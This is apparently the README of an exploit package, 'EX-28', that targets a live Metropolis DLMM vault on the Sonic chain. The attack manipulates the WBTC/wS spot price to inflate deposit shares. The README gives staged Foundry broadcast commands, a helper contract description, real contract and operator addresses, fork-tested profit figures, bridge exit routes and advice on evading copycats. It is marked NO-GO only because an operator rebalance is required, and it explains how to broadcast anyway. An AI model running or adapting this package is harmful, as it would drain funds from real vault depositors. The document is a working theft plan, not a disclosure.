# EX-28 — Metropolis DLMM Vaults spot-oracle deposit inflation — guarded broadcast package (NO-GO)

**Verdict at 2026-12-22 / Sonic block 84435990: NO-GO.** The bug is live (`checkPriceInDeviation=true`,
`isDepositsPaused=false`) and fork-proven, but realising any profit requires the privileged strategy
**operator** (`0x0F25e8280fB6a342c6bc54AF56d25c6e4ca0dAc0`) or defaultOperator Safe to call
`Strategy.rebalance` before queued withdrawals execute. No permissionless trigger exists (every
candidate reverts; see `../evidence/permissionless_gate_calls.txt`). The 600s cooldown IS bypassable
by using this package's helper (deposit recorded on helper, shares transferred to caller), but the
operator rebalance gate cannot be manufactured. This package is complete and guarded; do not
broadcast unless the operator gate is acceptable/you have a fresh permissionless trigger.

## Files

| File | Purpose |
|---|---|
| `Ex28Executor.sol` | Atomic Stage-1 helper: pulls USSD + WBTC, sells WBTC on WBTC/wS LB pair, deposits USSD into vault, restores WBTC/wS price, transfers leftover tokens + shares to caller. |
| `Ex28Attack.s.sol` | Standalone Foundry script (`vm.startBroadcast(PRIVATE_KEY)`), `STAGE=1|2|3`: 1 = deploy helper + approvals + atomic attack; 2 = queueWithdrawal; 3 = redeemQueuedWithdrawal after round advances. No forge-std. |
| `run.sh` | Preflight (chain-id 146, vault bytecode hash, paused/flagged/strategy/oracle guard, balances, estimated profit, stage-2 cooldown sim, stage-3 round check) → dry-run default → broadcast only with `CONFIRM_BROADCAST=YES`. |
| `unsigned_txs.json` | Unsigned calldata templates: helper deploy bytecode, approvals, sample attack d=300 USSD, queue, redeem. |
| `addresses.json` | Chain/contract/token/pair/operator/Safe/bridge token addresses. |
| `foundry.toml` | solc 0.8.24, via_ir, optimizer 200. |

## Environment variables (names only; never commit values)

- `RPC_URL` — Sonic RPC endpoint (public evidence endpoint `https://sonic-rpc.publicnode.com`; no key-bearing URL in files).
- `PRIVATE_KEY` — funded EOA key; read by script via `vm.envUint("PRIVATE_KEY")`; use a **fresh EOA** with no prior deposit into this vault so `userDeposited[sender]==0` and the immediate queue passes.
- `STAGE` — `1` attack, `2` queue, `3` redeem.
- `DEPOSIT_USSD` — USSD wei to deposit. Within-budget tested: `300000000000000000000` (300 USSD). Max attack model uses `20000000000000000000000` but token acquisition/exit out-of-liquidity at primary pair; see `../evidence/UNVERIFIED.md`.
- `WBTC_SELL_SATS` — optional, default `9000`. **At live pin 9000 sats max passing (lens ratio 9570 bps); 9500 sats ratio 9531 fails `OracleVault__PriceDeviation`; 10,000 sats ratio 9512 fails.**
- `MIN_SHARES` — required nonzero before broadcast (guard against wrong share accounting).
- `SHARES` — optional Stage-2 override; default `vault.balanceOf(sender)`.
- `ROUND` — Stage-3 required; integer printed by Stage-2 logs.
- `MIN_PROFIT_USD` — preflight profit threshold default `5`.
- `CONFIRM_BROADCAST` — must equal `YES` to pass `--broadcast`.

## Exact commands

```bash
cd execution-campaign/reports/EX-28-metropolis-dlmm-vaults-oracle-spot/broadcast
export RPC_URL=<sonic-rpc-url>               # e.g. https://sonic-rpc.publicnode.com
export PRIVATE_KEY=<fresh-funded-eoa-key>    # never commit; no key-bearing URL in files
export DEPOSIT_USSD=300000000000000000000    # 300 USSD (fits $500 budget; fork +9.52 USSD attack-only)
export WBTC_SELL_SATS=9000

# Stage 1: preflight + dry-run (no broadcast). Reverts if any guard/balance fails.
STAGE=1 MIN_PROFIT_USD=5 ./run.sh

# Stage 1 broadcast (only if you accept the operator lockup risk / have confirmed gate):
STAGE=1 MIN_SHARES=1 CONFIRM_BROADCAST=YES ./run.sh

# Stage 2: queue immediately (fresh EOA bypasses 600s cooldown thanks to helper deposit)
STAGE=2 CONFIRM_BROADCAST=YES ./run.sh     # dry-run first without CONFIRM_BROADCAST if desired

# Stage 3: WAIT for operator/defaultOperator rebalance. Preflight aborts until getCurrentRound() > ROUND.
ROUND=<round-from-stage2> STAGE=3 ./run.sh
ROUND=<round-from-stage2> STAGE=3 CONFIRM_BROADCAST=YES ./run.sh
```

## Addresses (Sonic chain ID 146)

- Vault `0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B` (WBTC/USSD OracleRewardVault; clone bytecode sha256 raw `e55956c65631751705d8e33fb51f54f6cfa489a2cedade39a9ec92479859a30e`).
- Strategy `0xA4bbA2e13b694b4001F9c27Fed821cad93B78194` (impl `0x579e857eedb2717d87e4c15683d0413cae9c3e5e`); vault impl `0xe19b636a6abee9c14eabb3f64e30c3304859bdb7`.
- Vault LB pair `0xa045679245701B148563B6699035E000A8cBd420`; manipulated WBTC/wS LB pair `0xf7eC55273d2Af90aCf56083B60de257D17DF15Ac` (binStep 20).
- DexLens `0x189F3FAEE49F744b76dC0B2549a20146E836aa37` / impl `0xe640b1ad57fdadf8aa60d715a455b40eb374d90b`; OracleHelper `0x504E0a7F328A3e89d76F4E41F6956Be4fC81f682` (deviationThreshold=5, twap=true, twapInterval=120; `checkPriceInDeviation=true` at pin).
- WBTC `0x0555E30da8f98308EdB960aa94C0Db47230d2B9c` (8 dec); USSD `0x000000000eCcFf26B795F73fb0A70d48da657fEf` (18 dec); wS `0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38`; USDC `0x29219dd400f2Bf60E5a23d13Be72B486D4038894`.
- Operator EOA `0x0F25e8280fB6a342c6bc54AF56d25c6e4ca0dAc0`; defaultOperator/factory owner/fee recipient Safe proxy `0xd1f2823f3aBF4b8c7Ad1B6629421b2618a5e28aF` (Gnosis Safe masterCopy `0x29fcB43b46531BcA003ddc8FCB67FFE91900C762`, 4 owners threshold 2).
- Exit pools: Metropolis USSD/USDC pair `0x12F1CaCDA05242ccfe4c7139a46b8545bD2b2537` (binStep 1); WBTC/USDC `0x0F3cd669e95e03B9f4d76a8D412b40ffa9699420`; USSD/wS `0x361F55337074ae43957204CB30fFBAbbCe4Fb837`.

## Expected output (fork-tested at pin 84435990)

- Stage 1 (d=300 USSD, sell 9,000 sats WBTC, 1-day-max AUM fee warp): helper attack returns `491,081,728,411,160,583,935,671,761` shares; activeId 8407360 restored; lens WBTC 1,868,704,690,279,987,625,417,980; redeem `outX=498,166` sats + `outY=86.231146...` USSD; **attack-only net +9.5163 USSD** (vs negative control `-2.7406 USSD`). Larger fork tests: d=500 → +14.2728 USSD; d=7,000 → +46.0354 USSD (`outX=2,441,389 sats`, `outY=5,951.616 USSD`); d=20,000 → +50.2785 USSD (attack-only; exit-infeasible).
- After Relay bridge/exit estimates: d=300 all-in net ≈ **$6.4**; d=480 ≈ $8.8; max all-in across sizes ≈ **$13.5 at d≈2,687** (capital-gated >$500). See `../evidence/calculations.txt`.
- Dry-run forge script emits `helper`, `shares` at Stage 1; `round` (live 14) at Stage 2; `outX_wbtc_sats`, `outY_ussd_wei` at Stage 3.

## Abort conditions

- chain-id != 146; vault bytecode hash changed; flagged for shutdown; strategy mismatch; deposits paused (Stage 1); `checkPriceInDeviation=false` (Stage 1); insufficient USSD/WBTC/S; Stage-1 estimated attack net < `MIN_PROFIT_USD`; Stage-2 `queueWithdrawal` simulation reverts (cooldown for a prior direct depositor → wait 600s or use fresh EOA); Stage-3 `getCurrentRound() <= ROUND` (operator has NOT rebalanced) or nothing redeemable; missing/nonzero `MIN_SHARES` on broadcast; `WBTC_SELL_SATS > 9500` (likely fails 5% guard); `CONFIRM_BROADCAST != YES`.
- **Rollback/exit plan if Stage 1 lands but later stages fail:** Stage 1 is atomic (price restored, shares in your wallet, leftover WBTC/USSD returned). If Stage 2/3 cannot complete because operator never rebalances, assets remain as vault shares (ERC20 `MVT`) plus leftover WBTC/USSD; no permissionless redeem path exists. You can hold shares, transfer them (cooldown bypass only helps queue, not execute), or wait for any future rebalance/setStrategy/emergencyMode (privileged). This lockup is the decisive NO-GO risk.

## Explorer / bridge / private-mempool

- Explorer: `https://explorer.soniclabs.com/address/0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B` (vault), strategy, LB pairs.
- Bridge: **Relay** (relay.link) ETH↔Sonic solver quotes (live captured 2026-12-22): USDC 200/300/20k inbound 0.09–0.10% (~$0.20/$0.29/$18.01), outbound 0.10–0.12% (~$0.23/$0.33/$20.03), timeEstimate 1–24/4 s; WBTC 10k sats inbound 9,925 sats (impact $0.022), outbound 10k sats → 9,648 (4.01% small-size) / 500k sats → 496,746 (1.07%) / 2.4M sats → 2,363,718 (1.93%), timeEstimate 4; native ETH→S 0.1 ETH → 6,145.45 S (0.60%). Full quote table in `../evidence/relay_quotes.json` and routes in `../evidence/cross_chain_routes.md`. Fallback bridges (Stargate/LayerZero/Sonic Gateway/CEX) not live-quoted (UNVERIFIED).
- Token acquisition: USSD on Metropolis `0x12F1...` (fork-proven 300 USDC → 300.029 USSD; 10,000 USDC → 10,000.018 USSD; 20,000 USDC reverts out-of-liquidity); WBTC via Relay bridge or thin WBTC/USDC pair `0x0F3cd...`.
- Private mempool: **Sonic has no Flashbots Protect / MEV Blocker / bloXroute / Merkle / Titan public builder endpoint for chain 146 identified.** Transactions go to Sonic validators/sequencer via RPC; mitigation: Stage 1 is a single atomic helper tx (cannot sandwich the internal manipulation/deposit/restore steps); submit directly to a reputable Sonic RPC with a fresh nonce and tight `MIN_SHARES`; copycats cannot steal queued shares from your EOA, but an earlier attacker deposit changes vault balances/lens and could cause your `MIN_SHARES` revert—re-run preflight. Stage 2/3 are non-profitable orderflow (queue/redeem only to yourself).
